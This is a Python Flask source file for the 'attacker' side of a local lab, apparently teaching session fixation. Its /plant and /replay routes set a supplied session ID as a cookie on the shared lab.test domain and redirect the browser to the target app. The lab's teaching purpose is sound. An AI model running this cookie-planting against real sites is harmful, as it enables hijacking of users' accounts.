"""Attacker app for the local lab."""
import re
from flask import Flask, redirect, render_template, request
try:
    from .lab_runtime import FRONTEND_DIR, ATTACKER_PORT, ATTACKER_URL, TARGET_URL, canonical_address, run_https
except ImportError:
    # Lets us run this file directly.
    from lab_runtime import FRONTEND_DIR, ATTACKER_PORT, ATTACKER_URL, TARGET_URL, canonical_address, run_https

app = Flask(__name__, template_folder=str(FRONTEND_DIR / 'templates'),
            static_folder=str(FRONTEND_DIR / 'static'))
canonical_address(app, ATTACKER_URL)
DEFAULT_SID = ''


@app.get('/')
def home():
    return render_template('evil.html', default_sid=request.args.get('sid', DEFAULT_SID),
                           trial_mode=request.args.get('mode'), target_url=TARGET_URL)


@app.get('/plant')
@app.get('/replay')
def plant():
    sid = request.args.get('sid', '')
    if not re.fullmatch(r'[A-Za-z0-9_-]{20,128}', sid):
        return 'Paste a real anonymous session ID from the target first.', 400
    # Send replays to the account page.
    destination = TARGET_URL + '/account?replay=1' if request.path == '/replay' else TARGET_URL
    response = redirect(destination)
    # Save the cookie before heading to the target.
    # The shared domain lets both apps use it.
    response.set_cookie('session', sid, domain='lab.test', path='/', secure=True, httponly=True, samesite='Lax')
    response.headers['Cache-Control'] = 'no-store'
    return response


def run():
    run_https(app, ATTACKER_URL, ATTACKER_PORT)


if __name__ == '__main__':
    run()
